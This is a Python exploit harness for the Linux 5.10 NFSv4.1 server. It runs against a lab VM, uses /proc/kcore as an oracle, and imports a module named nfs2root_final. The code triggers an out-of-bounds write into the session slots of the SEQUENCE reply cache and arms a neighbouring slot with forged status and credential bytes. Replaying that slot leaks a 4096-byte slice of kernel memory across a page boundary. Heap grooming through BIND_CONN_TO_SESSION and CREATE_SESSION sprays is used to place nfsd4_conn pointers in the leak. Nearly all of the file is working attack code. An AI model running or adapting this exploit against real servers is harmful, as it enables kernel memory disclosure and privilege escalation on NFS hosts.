#!/usr/bin/env python3
"""tail_emp.py -- empirical 4096-byte cross-page DRC read on lab inst-1.

Instrument only: /proc/kcore is an oracle on the disposable lab VM.

Why this file exists
--------------------
A previous run armed the slot at page offset 0xF60 correctly (datalen=4096,
gi=GROUP_INFO, flags=0x0E) but then replayed it with a *candidate list* of
seqids.  A candidate equal to slot->sl_seqid+1 takes the STORE path
(check_slot_seqid() returns nfs_ok for seqid == slot_seqid+1), and
nfsd4_store_cache_entry() calls free_svc_cred() -> put_group_info(GROUP_INFO)
-> #PF on the read-only IDT page (nfsd4_sequence_done+0xb4).

5.10 check_slot_seqid() semantics (fs/nfsd/nfs4state.c), slot INUSE clear:
    seqid == slot->sl_seqid + 1  ->  nfs_ok          -> STORE  (fatal here)
    seqid == slot->sl_seqid      ->  nfserr_replay_cache -> REPLAY (wanted)
    anything else                ->  nfserr_seq_misordered
So this harness reads t->sl_seqid from kcore immediately before *every*
replay, re-checks the whole replay pre-condition set, and sends exactly one
seqid: the one just read.  There is no candidate list and no fallback.

Modes
  find                 create 42-slot sessions until one owns the page-offset
                       0xF60 slot; print t, w and the kcore confirmation
  arm   [nslot]        find 0xF60 target, arm it with ONE 64-byte corrupt_tag
                       on the 0xF00 writer, verify by kcore, replay exactly once
                       (byte-exact vs kcore), live re-read, 30 replays, disarm
  adj   [n] [groom]    adjacency statistics, kcore only (no OOB write)
                       groom = none | preconn
"""
import json
import os
import socket
import struct
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, ROOT)
sys.path.insert(0, HERE)
import nfs2root_final as F                                       # noqa: E402
import perm_inst1 as P                                           # noqa: E402
from kcore import KCore                                          # noqa: E402

SLOT = 0x60
SLOT_STRIDE = 0x60
GROUP_INFO = 0xFFFFFE0000000008
CACHETHIS, INITIALIZED, CACHED, INUSE = 0x02, 0x04, 0x08, 0x01
DATALEN = int(os.environ.get("TAIL_DATALEN", "4096"), 0)
HOST = os.environ.get("AIM_HOST", "10.0.3.50")
PORT = int(os.environ.get("AIM_PORT", "2049"))
MARKSEQ = 0x00532700
REPLAY_CACHE_LE = 0xFA2A0000     # nfserr_replay_cache(11002) as a LE u32
HLO, HHI = F.HLO, F.HHI
MODLO, MODHI = F.MODLO, F.MODHI
STATUS = {0: "OK", 10001: "BADHANDLE", 10008: "NOMEM", 10018: "INVAL",
          10022: "STALE", 10025: "BAD_SESSION", 10026: "BADSLOT",
          10027: "BAD_SEQID", 10043: "TOO_MANY_OPS", 10058: "REP_TOO_BIG",
          10063: "SEQ_MISORDERED", 10067: "CONN_NOT_BOUND",
          10074: "JUKEBOX", 10076: "SEQ_FALSE_RETRY",
          10085: "REP_TOO_BIG_TO_CACHE", 10090: "REQ_TOO_BIG"}

_fh = [None]


def L(msg=""):
    print(msg, flush=True)
    if _fh[0] is not None:
        _fh[0].write(msg + "\n")
        _fh[0].flush()


def sname(st):
    if isinstance(st, str):
        return st
    return "%s/%s" % (st, STATUS.get(st, "?"))


def k64(b, o):
    return struct.unpack_from("<Q", b, o)[0]


# ------------------------------------------------------------------- RPC layer
class RPC:
    """Tolerant NFSv4.1/TCP client: returns the compound body even when the
    compound status is an error (a replayed slot can carry sl_status != 0)."""

    def __init__(self):
        self.s = socket.create_connection((HOST, PORT), timeout=10)
        self.s.settimeout(30)
        self.xid = 0x50000000 + (os.getpid() & 0xfff)
        self.full = b""

    def call(self, body, flavor=F.AUTH_NULL):
        self.xid += 1
        msg = F.rpc(self.xid, body, flavor)
        self.s.sendall(struct.pack(">I", 0x80000000 | len(msg)) + msg)
        d = self.recv()
        self.full = d or b""
        if not d or len(d) < 24:
            return None, b"", self.full
        if d[8:12] != b"\x00\x00\x00\x00":
            return "rpc_denied_%d" % struct.unpack(">I", d[8:12])[0], b"", d
        off = 20 + ((struct.unpack(">I", d[16:20])[0] + 3) // 4) * 4
        if off + 4 > len(d):
            return None, b"", d
        if F.u32(d, off) != 0:                        # RPC accept_stat
            return "accept_stat_%d" % F.u32(d, off), b"", d
        return F.u32(d, off + 4), d[off + 4:], d

    def recv(self):
        data, last = b"", False
        while not last:
            h = self.s.recv(4)
            if len(h) < 4:
                return None
            n = struct.unpack(">I", h)[0]
            last = bool(n & 0x80000000)
            n &= 0x7FFFFFFF
            chunk = b""
            while len(chunk) < n:
                p = self.s.recv(n - len(chunk))
                if not p:
                    return None
                chunk += p
            data += chunk
        return data

    def close(self):
        try:
            self.s.close()
        except OSError:
            pass


def exchange_id(nf):
    r = nf.call(F.compound(b"", [F.p32(F.OP_EXCHANGE_ID)
                                 + F.p64(int.from_bytes(os.urandom(8), "big"))
                                 + F.opaque(b"te-" + os.urandom(6).hex().encode())
                                 + F.p32(0) + F.p32(0) + F.p32(0)]))[1]
    st, ops = F.walk(r)
    if not ops:
        raise RuntimeError("EXCHANGE_ID %s" % sname(st))
    return struct.unpack_from(">Q", r, ops[0][2])[0]


_cs = {}


def create_sess(nf, clid, nslots=42):
    seqno = _cs.get(clid, 0) + 1
    _cs[clid] = seqno
    st, r, _ = nf.call(F.compound(b"", [F.create_session(clid, seqno,
                                                        F.CACHED, nslots)]))
    st2, ops = F.walk(r)
    if not ops or ops[0][1]:
        raise RuntimeError("CREATE_SESSION(%d) %s" % (nslots, sname(st2)))
    o = ops[0][2]
    return r[o:o + 16], F.u32(r, o + 36)


def seq(nf, sid, seqid, cachethis, slot, tag=b"", flavor=F.AUTH_NULL):
    return nf.call(F.compound(tag, [F.sequence(sid, seqid, cachethis, slot)]),
                   flavor)


def prime(nf, sid, nslots, uid0=5000, gid0=7000, gids_n=14, seqid=1,
          slots=None):
    """AUTH_UNIX, one distinct uid + 14 distinct gids per slot, empty tag so
    sl_datalen stays 0 (no OOB write from the prime itself)."""
    ok = 0
    for i in (range(nslots) if slots is None else slots):
        F.CRED[0] = (uid0 + i, [gid0 + gids_n * i + k for k in range(gids_n)],
                     b"t%04d" % (uid0 + i))
        try:
            st = seq(nf, sid, seqid, 1, i, b"", F.AUTH_UNIX)[0]
        finally:
            F.CRED[0] = None
        if st == 0:
            ok += 1
    return ok


def disarm_tag():
    """Destroy-safe overwrite for an armed neighbour: gi=0 (no put_group_info),
    no principals, uid/gid 0xFFFFFFFE and flavor RPCSEC_GSS so same_creds()
    can never match again."""
    return P.disarm_tag(0)


# ------------------------------------------------------------------ kcore bits
def map_slots(kc, sess, n):
    return [P.read_slot(kc, P.slot_addr(kc, sess, i)) for i in range(n)]


def page_counts(m):
    d = {}
    for s in m:
        d[s["page"]] = d.get(s["page"], 0) + 1
    return {("%#x" % k): v for k, v in d.items()}


def find_tail(m):
    """t = the slot at page offset 0xF60, w = the slot at t-0x60 (0xF00)."""
    by_addr = {s["addr"]: i for i, s in enumerate(m)}
    for i, s in enumerate(m):
        if s["off"] == 0xF60:
            w = by_addr.get(s["addr"] - SLOT_STRIDE)
            if w is None:
                continue
            if m[w]["off"] != 0xF00 or m[w]["page"] != s["page"]:
                continue
            return i, w
    return None, None


def conn_recs(raw, span=0x1000, step=0x40, start=0):
    """nfsd4_conn-shaped records: cb (module text) at +0x28, cn_xprt at +0x10,
    cn_session at +0x30, small flags byte at +0x38."""
    out = []
    for o in range(start, min(span, len(raw)) - 0x40 + 1, step):
        cb = k64(raw, o + 0x28)
        if not (MODLO <= cb < MODHI):
            continue
        xp = k64(raw, o + 0x10)
        se = k64(raw, o + 0x30)
        if not (HLO <= xp < HHI and HLO <= se < HHI):
            continue
        if raw[o + 0x38] > 3:
            continue
        out.append(dict(o=o, q0=k64(raw, o), q8=k64(raw, o + 8), xp=xp,
                        nx=k64(raw, o + 0x18), pr=k64(raw, o + 0x20), cb=cb,
                        ses=se, flags=raw[o + 0x38]))
    return out


def classify_page(kc, page):
    try:
        raw = kc.read(page, 0x1000)
    except (ValueError, OSError) as exc:
        return "ERR", [], b"", str(exc)
    recs = conn_recs(raw)
    if recs:
        return "a", recs, raw, ""
    if raw.count(0) == 0x1000:
        return "c", [], raw, ""
    return "b", [], raw, ""


OP_BIND_CONN = 41


def bind_conn(nf, sid, d=1):
    """Solo BIND_CONN_TO_SESSION: alloc_conn() + nfsd4_init_conn() keeps one
    persistent 64-byte nfsd4_conn for this (xprt, session) pair."""
    body = F.p32(OP_BIND_CONN) + sid + F.p32(d) + F.p32(0)
    st, r, _ = nf.call(F.compound(b"", [body]))
    st2, ops = F.walk(r)
    return st2, (ops[0][1] if ops else None)


def spray_conns(sid, n):
    keep = []
    for _ in range(n):
        c = RPC()
        try:
            st, ost = bind_conn(c, sid)
        except OSError as exc:
            st, ost = repr(exc), None
        keep.append(dict(c=c, status=st, op=ost))
    return keep


def slot_like_page(raw):
    """Offsets of nfsd4_slot-shaped objects (0x60 stride) in a slab page."""
    hits = []
    for o in range(0, 0x1000 - 0x60 + 1, 0x60):
        gi = k64(raw, o + 0x10)
        if not (HLO <= gi < HHI) or gi % 8:
            continue
        if raw[o + 0x46] & ~0x1F:
            continue
        if struct.unpack_from("<I", raw, o + 0x40)[0] > 0x2000:
            continue
        hits.append(o)
    return hits


def classify2(kc, page):
    """('a'|'s'|'c'|'b', detail) for the physical page `page`."""
    try:
        raw = kc.read(page, 0x1000)
    except (ValueError, OSError) as exc:
        return "ERR", dict(err=str(exc), raw=b"")
    recs = conn_recs(raw)
    if recs:
        return "a", dict(recs=recs, raw=raw)
    hits = slot_like_page(raw)
    if hits:
        return "s", dict(slots=hits, raw=raw)
    if raw.count(0) == 0x1000:
        return "c", dict(raw=raw)
    return "b", dict(raw=raw)


def page_kind(raw):
    if raw.count(0) == 0x1000:
        return "zero"
    n = len(conn_recs(raw))
    return "conn-page(%d)" % n if n else "other"


def slot_ok_for_replay(s):
    """The exact pre-condition set required so that a SEQUENCE with
    seqid == sl_seqid takes the replay branch AND nfsd4_sequence_done()
    skips nfsd4_store_cache_entry().

    The second half is subtle and was measured, not guessed:
      nfsd4_sequence() returns nfsd4_replay_cache_entry()'s value, which is
      slot->sl_status; nfsd4_proc_compound() then runs `cstate->status =
      status` (out:) and nfsd4_sequence_done() only skips the DRC store when
      cstate->status == nfserr_replay_cache.  Disassembly of the running
      module: `cmpl $0xfa2a0000,0x33c(%rdi)` = nfserr_replay_cache = 11002
      (0x2afa) in network byte order, i.e. slot bytes {00,00,2a,fa}.
      Those bytes land at t+0x04..0x07, which the OOB copy fills from
      payload[29..32]: payload[29..31] = be32(tag length) and payload[32] =
      tag[0].  A 42-byte tag whose first byte is 0xFA therefore sets
      sl_status = nfserr_replay_cache -- that is what short_tag() is for.
      Without it the "replay" re-runs free_svc_cred() -> put_group_info(
      GROUP_INFO) -> #PF (observed: nfsd4_sequence_done+0xb4).
    """
    return (s["datalen"] == DATALEN and s["opcnt"] == 1
            and s["flags"] & (CACHETHIS | INITIALIZED | CACHED) == 0x0E
            and not s["flags"] & INUSE
            and s["gi"] == GROUP_INFO and s["uid"] == 0xFFFFFFFF
            and s["status"] == REPLAY_CACHE_LE)


def diff_bytes(a, b):
    return [(i, a[i], b[i]) for i in range(min(len(a), len(b))) if a[i] != b[i]]


# =================================================================== mode: find
def pick_target(nf, clid, kc, nslot=42, tries=12, uidbase=5000):
    """Create sessions until one owns a slot at page offset 0xF60 whose
    predecessor slot sits at 0xF00 (so Succ(w) == t)."""
    for a in range(tries):
        sid, reqs = create_sess(nf, clid, nslot)
        ok = prime(nf, sid, nslot, uid0=uidbase, gid0=7000)
        sess, _ = P.find_session(kc, sid)
        if not sess:
            L("[find] session %s not found in kcore" % sid.hex())
            continue
        m = map_slots(kc, sess, nslot)
        t, w = find_tail(m)
        L("[find] try %d sid=%s primed=%d/%d maxreqs=%d pages=%s -> t=%s w=%s"
          % (a, sid.hex(), ok, nslot, reqs, page_counts(m), t, w))
        if t is not None:
            return dict(sid=sid, sess=sess, m=m, t=t, w=w, tries=a + 1)
    return None


def report_layout(m, t, w):
    L("[lay] t=%d addr=%#x page=%#x off=%#x seqid=%#x status=%s datalen=%d"
      " opcnt=%d flags=%#04x uid=%#x gid=%#x gi=%#x flavor=%d"
      % (t, m[t]["addr"], m[t]["page"], m[t]["off"], m[t]["seqid"],
         sname(m[t]["status"]), m[t]["datalen"], m[t]["opcnt"], m[t]["flags"],
         m[t]["uid"], m[t]["gid"], m[t]["gi"], m[t]["flavor"]))
    L("[lay] w=%d addr=%#x page=%#x off=%#x seqid=%#x status=%s datalen=%d"
      " opcnt=%d flags=%#04x uid=%#x gi=%#x"
      % (w, m[w]["addr"], m[w]["page"], m[w]["off"], m[w]["seqid"],
         sname(m[w]["status"]), m[w]["datalen"], m[w]["opcnt"], m[w]["flags"],
         m[w]["uid"], m[w]["gi"]))
    L("[lay] Succ(w) == t: %s ; same page: %s ; arm write covers"
      " [%#x,%#x) inside page %#x: %s"
      % (m[w]["addr"] + SLOT == m[t]["addr"], m[w]["page"] == m[t]["page"],
         m[w]["addr"] + 0x47, m[w]["addr"] + 0x47 + 100, m[t]["page"],
         (m[w]["addr"] + 0x47 + 100) <= m[t]["page"] + 0x1000))


def mode_find(nslot=42):
    kc = KCore()
    nf = RPC()
    clid = exchange_id(nf)
    r = pick_target(nf, clid, kc, nslot)
    if not r:
        L("[find] no 0xF60 slot in %d sessions" % 12)
        return 4
    report_layout(r["m"], r["t"], r["w"])
    L("[find] sessionid=%s sess=%#x t=%d w=%d" % (r["sid"].hex(), r["sess"],
                                                  r["t"], r["w"]))
    return 0


# ================================================================== mode: arm
def replay_exact(nf, sid, t, taddr, kc, datalen=DATALEN):
    """ONE replay, seqid read from kcore microseconds before the send, and
    only after the full replay pre-condition set has been re-verified."""
    before = P.read_slot(kc, taddr)
    if not slot_ok_for_replay(before):
        raise RuntimeError("slot t not in replayable state: %r"
                           % {k: before[k] for k in
                              ("seqid", "status", "datalen", "opcnt", "flags",
                               "uid", "gi")})
    sq = before["seqid"]
    st, body, full = seq(nf, sid, sq, 1, t)              # AUTH_NULL
    blob = full[-datalen:] if len(full) >= datalen else b""
    return sq, st, blob, full, before


def mode_arm(nslot=42, nrep=30, uidbase=5000):
    kc = KCore()
    nf = RPC()
    clid = exchange_id(nf)
    r = pick_target(nf, clid, kc, nslot, uidbase=uidbase)
    if not r:
        L("[!] no 0xF60 slot")
        return 4
    sid, sess, m, t, w = r["sid"], r["sess"], r["m"], r["t"], r["w"]
    taddr = m[t]["addr"]
    np_ = (taddr & ~0xFFF) + 0x1000
    nxt = 0x1000 - ((taddr + 0x47) & 0xFFF)
    report_layout(m, t, w)
    L("[arm] sessionid=%s sess=%#x ; window=[%#x,%#x) ; next page %#x starts at"
      " blob offset %d (%#x) ; next page now: %s"
      % (sid.hex(), sess, taddr + 0x47, taddr + 0x47 + DATALEN, np_, nxt, nxt,
         page_kind(kc.read(np_, 0x1000))))

    # ---- step 2: arm t through w with two solo SEQUENCE stores
    #   (a) corrupt_tag(4096): 64-byte tag -> datalen/opcnt/flags/cred
    #   (b) short_tag(GROUP_INFO): 42-byte tag, tag[0]=0xFA -> sl_status
    #       becomes nfserr_replay_cache so sequence_done() skips the store
    L("[arm] each store copies 32+taglen bytes from w+0x47 = %#x ; the 64-byte"
      " tag therefore writes t+0x00..t+0x46 (%#x..%#x), all inside page %#x:"
      " %s" % (m[w]["addr"] + 0x47, taddr, taddr + 0x46, m[t]["page"],
               (taddr + 0x46) < m[t]["page"] + 0x1000))
    sq_a = P.read_slot(kc, m[w]["addr"])["seqid"] + 1
    L("[arm] (a) SEQ(w=%d, seqid=%d == w.sl_seqid+1, cachethis=1, tag=64"
      " corrupt_tag(%d), AUTH_NULL)" % (w, sq_a, DATALEN))
    t_arm = time.time()
    st_a = seq(nf, sid, sq_a, 1, w, F.corrupt_tag(DATALEN))[0]
    ta1 = P.read_slot(kc, taddr)
    L("[arm] (a) status=%s ; t: seqid=%#x status=%#010x datalen=%d opcnt=%d"
      " flags=%#04x uid=%#x gid=%#x gi=%#x flavor=%d t[0:8]=%s"
      % (sname(st_a), ta1["seqid"], ta1["status"], ta1["datalen"],
         ta1["opcnt"], ta1["flags"], ta1["uid"], ta1["gid"], ta1["gi"],
         ta1["flavor"], ta1["raw"][:8].hex()))
    sq_b = P.read_slot(kc, m[w]["addr"])["seqid"] + 1
    L("[arm] (b) SEQ(w=%d, seqid=%d == w.sl_seqid+1, cachethis=1, tag=42"
      " short_tag(GROUP_INFO) tag[0]=0xFA, AUTH_NULL)" % (w, sq_b))
    st_b = seq(nf, sid, sq_b, 1, w, F.short_tag(GROUP_INFO))[0]
    t_armed = time.time()
    L("[arm] (b) status=%s" % sname(st_b))
    ta = P.read_slot(kc, taddr)
    tw = P.read_slot(kc, m[w]["addr"])
    gi_raw = kc.read(tw["gi"], 0x10) if tw["gi"] else b""
    ng = struct.unpack_from("<i", gi_raw, 4)[0] if len(gi_raw) >= 8 else None
    L("[arm] kcore t after arm: seqid=%#x status=%#010x (nfserr_replay_cache?"
      " %s) datalen=%d opcnt=%d flags=%#04x uid=%#x gid=%#x gi=%#x flavor=%d"
      " rawp=%#x prin=%#x targ=%#x t[0:8]=%s"
      % (ta["seqid"], ta["status"], ta["status"] == REPLAY_CACHE_LE,
         ta["datalen"], ta["opcnt"], ta["flags"], ta["uid"], ta["gid"],
         ta["gi"], ta["flavor"], ta["rawp"], ta["prin"], ta["targ"],
         ta["raw"][:8].hex()))
    L("[arm] kcore w after arm: uid=%#x gid=%#x flavor=%d gi=%#x"
      " (GROUP_INFO? %s, ngroups=%s) seqid=%#x datalen=%d"
      % (tw["uid"], tw["gid"], tw["flavor"], tw["gi"], tw["gi"] == GROUP_INFO,
         ng, tw["seqid"], tw["datalen"]))
    L("[arm] arming took %.3fs" % (t_armed - t_arm))
    if not slot_ok_for_replay(ta):
        L("[!] t not in the exact replay pre-condition state -> NOT replaying"
          " (a store on it would free_svc_cred(GROUP_INFO))")
        return 5

    # ---- step 3: exactly one replay
    sq, st, blob, full, before = replay_exact(nf, sid, t, taddr, kc)
    t_last = time.time()
    L("[rep] SEQ(t=%d, seqid=%#x == kcore t.sl_seqid, cachethis=1, AUTH_NULL)"
      " -> compound status=%s len(full)=%d blob=%d"
      % (t, sq, sname(st), len(full), len(blob)))
    if not blob:
        L("[!] no blob")
        return 6
    A = kc.read(taddr + 0x47, DATALEN)
    B = kc.read(taddr + 0x47, DATALEN)
    exact = (blob == A)
    stable = (A == B)
    first = next((i for i in range(len(blob)) if blob[i] != A[i]), None)
    L("[rep] blob == kcore.read(t+0x47,%d): %s (first mismatch %s) ; kcore"
      " stable across the comparison: %s" % (DATALEN, exact, first, stable))
    L("[rep] blob[0:%d] (t.sl_data + slot-page slack) = %s" % (nxt,
                                                               blob[:nxt].hex()))
    L("[rep] next page %#x first 0x40 = %s" % (np_, blob[nxt:nxt + 0x40].hex()))
    L("[rep] kcore next page 0x40        = %s" % kc.read(np_, 0x40).hex())
    L("[rep] blob[nxt:] == kcore.read(next page, %d): %s"
      % (DATALEN - nxt, blob[nxt:] == kc.read(np_, DATALEN - nxt)))
    probe = kc.read(np_, 16)
    pos = blob.find(probe) if probe.count(0) != 16 else blob.find(probe)
    L("[rep] search: first occurrence of the next page's first 16 bytes in the"
      " blob = offset %s (expected %d)" % (pos, nxt))
    hdr = conn_recs(blob, start=nxt, step=1)
    L("[rep] next page kind (kcore)=%s ; conn-shaped records in the leaked"
      " slice=%d ; in kcore page=%d"
      % (page_kind(kc.read(np_, 0x1000)), len(hdr),
         len(conn_recs(kc.read(np_, 0x1000)))))
    for rec in hdr[:8]:
        L("      page+%#04x xp=%#x nx=%#x pr=%#x cb=%#x ses=%#x flags=%d"
          % (rec["o"] - nxt, rec["xp"], rec["nx"], rec["pr"], rec["cb"],
             rec["ses"], rec["flags"]))

    # ---- step 4: live re-read after kmalloc-64 / kmalloc-96 churn
    blob0 = blob
    keep = []
    for _ in range(32):                     # 32 fresh nfsd4_conn + svc_xprt
        c = RPC()
        keep.append(c)
        seq(c, sid, MARKSEQ + 2, 0, 1)      # bind: alloc_conn()
    for _ in range(64):                     # alloc_conn + free_conn per call
        seq(nf, sid, 0, 0, 1)
    extra = []
    newslots = []
    for _ in range(4):                      # kmalloc-96 churn: 4*42 slots
        s2, _ = create_sess(nf, clid, nslot)
        extra.append(s2)
        s2s, _ = P.find_session(kc, s2)
        if s2s:
            mm = map_slots(kc, s2s, nslot)
            newslots += [(i, s_) for i, s_ in enumerate(mm) if s_["page"] == np_]
            prime(nf, s2, nslot, uid0=9000 + 100 * len(extra), gid0=11000)
    L("[live] churn: 32 conns + 64 conn alloc/free + %d extra 42-slot sessions;"
      " %d of their slots landed in the next page %#x"
      % (len(extra), len(newslots), np_))
    kun = kc.read(taddr + 0x47, DATALEN)
    blob1 = blob0
    sq2, st2, blob1, full1, _ = replay_exact(nf, sid, t, taddr, kc)
    kpost = kc.read(taddr + 0x47, DATALEN)
    ch = diff_bytes(blob0, blob1)
    kch = diff_bytes(kun, kpost)
    L("[live] replay #2 seqid=%#x status=%s blob=%d changed=%d (of which in the"
      " next page: %d) ; blob1 == kcore after churn: %s"
      % (sq2, sname(st2), len(blob1), len(ch), sum(1 for i, _, _ in ch
                                                  if i >= nxt),
         blob1 == kpost))
    L("[live] changed bytes (blob) = %s" % [(i, "%02x" % a, "%02x" % b)
                                            for i, a, b in ch[:12]])
    L("[live] changed bytes (kcore) = %s" % [(i, "%02x" % a, "%02x" % b)
                                             for i, a, b in kch[:12]])
    L("[live] same index set: %s ; same values: %s"
      % (set(i for i, _, _ in ch) == set(i for i, _, _ in kch),
         ch == kch))
    L("[live] blob1[%#x:%#x] = %s" % (nxt, nxt + 0x30,
                                      blob1[nxt:nxt + 0x30].hex()))

    # ---- 30 consecutive replays, kcore-verified each time
    okn, fails, t_first_fail = 0, [], None
    for i in range(nrep):
        try:
            sqi, sti, bi, fi, _ = replay_exact(nf, sid, t, taddr, kc)
        except RuntimeError as exc:
            fails.append((i, "precondition: %s" % exc))
            t_first_fail = t_first_fail or time.time()
            break
        if not bi:
            fails.append((i, "no blob (status %s, len %d)"
                          % (sname(sti), len(fi))))
            t_first_fail = t_first_fail or time.time()
            continue
        Ki = kc.read(taddr + 0x47, DATALEN)
        Ki2 = kc.read(taddr + 0x47, DATALEN)
        if bi == Ki and Ki == Ki2:
            okn += 1
        elif bi == Ki:
            okn += 1                     # blob matched the kcore read it raced
        else:
            fails.append((i, "blob!=kcore first mismatch %s"
                          % next((k for k in range(DATALEN)
                                  if bi[k] != Ki[k]), None)))
            t_first_fail = t_first_fail or time.time()
    t_end = time.time()
    L("[drc] %d consecutive replays of the same armed slot: %d byte-identical"
      " to a quiescent kcore read, %d failures %s" % (nrep, okn, len(fails),
                                                      fails[:6]))

    # ---- cleanup: make the slot free-safe so the client lease can expire
    seqid_disarm = P.read_slot(kc, m[w]["addr"])["seqid"] + 1
    std = seq(nf, sid, seqid_disarm, 1, w, disarm_tag())[0]
    td = P.read_slot(kc, taddr)
    L("[dis] disarm SEQ(w=%d, seqid=%d) -> %s ; t now uid=%#x gi=%#x datalen=%d"
      " (gi==0 => put_group_info skipped if the lease reaper frees the slot)"
      % (w, seqid_disarm, sname(std), td["uid"], td["gi"], td["datalen"]))

    L("")
    L("[time] arm -> last replay = %.2fs ; arm -> end = %.2fs (client lease 90s)"
      % (t_end - t_arm, t_end - t_arm))
    out = dict(sid=sid.hex(), sess=sess, t=t, w=w, taddr=taddr,
               t_off=m[t]["off"], w_off=m[w]["off"],
               arm_seqids=[sq_a, sq_b], arm_status=[st_a, st_b],
               replay_seqid=sq,
               replay_status=st, blob_len=len(blob), exact=exact,
               stable=stable, next_page=np_, next_off=nxt,
               changed=len(ch), changed_idx=[i for i, _, _ in ch],
               drc_ok=okn, nrep=nrep, fails=[list(f) for f in fails],
               secs_arm_to_last=round(t_end - t_arm, 2),
               t_after=dict(seqid=ta["seqid"], status=ta["status"],
                            datalen=ta["datalen"], opcnt=ta["opcnt"],
                            flags=ta["flags"], uid=ta["uid"],
                            gi="%#x" % ta["gi"]),
               w_after=dict(uid=tw["uid"], gi="%#x" % tw["gi"], ngroups=ng,
                            seqid=tw["seqid"]),
               blob_head=blob[:nxt].hex(), next_head=blob[nxt:nxt + 0x40].hex(),
               disarm=dict(status=std, uid=td["uid"], gi="%#x" % td["gi"]))
    with open(os.path.join(HERE, "tail_emp_arm.json"), "w") as fh:
        json.dump(out, fh, indent=1)
    with open(os.path.join(HERE, "tail_emp_blob.bin"), "wb") as fh:
        fh.write(blob0)
    with open(os.path.join(HERE, "tail_emp_page2.bin"), "wb") as fh:
        fh.write(kc.read(np_, 0x1000))
    return 0


# ================================================================= mode: live
def mode_live(nslot=42, nrep=30, maxvictims=10):
    """Prove the blob is a live direct-map read: arm the 0xF60 slot, take a
    blob, change the *next* physical page, take another blob, and show the
    second blob's delta is byte-identical to the kcore delta.

    TAIL_GROOM=<n> sprays n persistent BIND_CONN_TO_SESSION kmalloc-64
    nfsd4_conns (on a throwaway session) before the victim session is made.
    """
    kc = KCore()
    nf = RPC()
    clid = exchange_id(nf)
    groom = int(os.environ.get("TAIL_GROOM", "0"))
    spray, gsid = [], None
    if groom:
        gsid, _ = create_sess(nf, clid, nslot)
        spray = spray_conns(gsid, groom)
        L("[live] groom: %d BIND_CONN_TO_SESSION conns on throwaway session %s"
          " (%d ok)" % (groom, gsid.hex(),
                        sum(1 for x in spray if x["status"] == 0)))
    for attempt in range(int(maxvictims)):
        sid, _ = create_sess(nf, clid, nslot)
        prime(nf, sid, nslot, uid0=7000 + 100 * attempt, gid0=9000)
        sess, _ = P.find_session(kc, sid)
        if not sess:
            continue
        m = map_slots(kc, sess, nslot)
        t, w = find_tail(m)
        if t is None:
            L("[v%02d] no 0xF60 slot (pages=%s)" % (attempt, page_counts(m)))
            continue
        taddr = m[t]["addr"]
        npg = (taddr & ~0xFFF) + 0x1000
        nxt = 0x1000 - ((taddr + 0x47) & 0xFFF)
        kind, info = classify2(kc, npg)
        own = [i for i, s_ in enumerate(m) if s_["page"] == npg]
        L("[v%02d] sid=%s t=%d@%#x w=%d pages=%s ; next page %#x kind=%s"
          " conns=%d slot-like=%d own-in-next=%s"
          % (attempt, sid.hex(), t, taddr, w, page_counts(m), npg, kind,
             len(info.get("recs", [])), len(info.get("slots", [])), own))

        want = os.environ.get("TAIL_WANT")
        if want and kind != want:
            L("[v%02d] next page kind=%s != %s -> skip" % (attempt, kind, want))
            continue

        # ---- arm + first blob
        t_arm = time.time()
        sq_a = P.read_slot(kc, m[w]["addr"])["seqid"] + 1
        st_a = seq(nf, sid, sq_a, 1, w, F.corrupt_tag(DATALEN))[0]
        sq_b = P.read_slot(kc, m[w]["addr"])["seqid"] + 1
        st_b = seq(nf, sid, sq_b, 1, w, F.short_tag(GROUP_INFO))[0]
        ta = P.read_slot(kc, taddr)
        if not slot_ok_for_replay(ta):
            L("[v%02d] arm (a) %s (b) %s -> NOT replayable, no store sent"
              % (attempt, sname(st_a), sname(st_b)))
            continue
        sq, st, blob0, full0, _ = replay_exact(nf, sid, t, taddr, kc)
        A0 = kc.read(taddr + 0x47, DATALEN)
        L("[v%02d] arm (a) %s (b) %s ; t seqid=%#x status=%#010x datalen=%d"
          " opcnt=%d flags=%#04x gi=%#x uid=%#x ; replay seqid=%#x -> %s blob=%d"
          " exact=%s" % (attempt, sname(st_a), sname(st_b), ta["seqid"],
                         ta["status"], ta["datalen"], ta["opcnt"], ta["flags"],
                         ta["gi"], ta["uid"], sq, sname(st), len(blob0),
                         blob0 == A0))

        recs0 = conn_recs(blob0, start=nxt, step=1)
        if recs0:
            L("[v%02d] blob#1 already exposes %d nfsd4_conn records in the next"
              " page:" % (attempt, len(recs0)))
            for r in recs0[:4]:
                L("       page+%#04x xp=%#x nx=%#x pr=%#x cb=%#x cn_session=%#x"
                  " flags=%d" % (r["o"] - nxt, r["xp"], r["nx"], r["pr"],
                                 r["cb"], r["ses"], r["flags"]))

        # ---- perturb the next physical page
        acts, keep = [], []
        A1 = A0
        if own:
            i = own[0]
            sq2 = P.read_slot(kc, m[i]["addr"])["seqid"] + 1
            F.CRED[0] = (0xAAAA0000 + attempt,
                         [0xBBBB0000 + k for k in range(14)], b"pv%03d" % attempt)
            stp = seq(nf, sid, sq2, 1, i, b"", F.AUTH_UNIX)[0]
            F.CRED[0] = None
            acts.append("re-prime own slot %d inside the next page: %s"
                        % (i, sname(stp)))
            A1 = kc.read(taddr + 0x47, DATALEN)
            if A1 != A0:
                L("[v%02d] %s -> kcore changed in %d bytes"
                  % (attempt, acts[-1], len(diff_bytes(A0, A1))))
        if A1 == A0:
            keep = spray_conns(sid, 128)
            nok = sum(1 for x in keep if x["status"] == 0)
            acts.append("BIND_CONN_TO_SESSION x128 (%d bound) -> kmalloc-64 fill"
                        % nok)
            A1 = kc.read(taddr + 0x47, DATALEN)
            L("[v%02d] %s -> kcore changed in %d bytes"
              % (attempt, acts[-1], len(diff_bytes(A0, A1))))
            if A1 == A0 and kind in ("s", "b", "c"):
                for j in range(3):          # fill a free kmalloc-96 slab page
                    s2, _ = create_sess(nf, clid, nslot)
                    s2s, _ = P.find_session(kc, s2)
                    if not s2s:
                        continue
                    mm = map_slots(kc, s2s, nslot)
                    hit = [(k_, s_) for k_, s_ in enumerate(mm) if s_["page"] == npg]
                    for k_, _s in hit:
                        F.CRED[0] = (0xCCCC0000 + 16 * j + k_,
                                     [0xDDDD0000 + 14 * k_ + q for q in range(14)],
                                     b"pn%03d" % k_)
                        stp = seq(nf, s2, 1, 1, k_, b"", F.AUTH_UNIX)[0]
                        F.CRED[0] = None
                        acts.append("new session %d slot %d is in the next page"
                                    " -> primed %s" % (j, k_, sname(stp)))
                    if hit:
                        A1 = kc.read(taddr + 0x47, DATALEN)
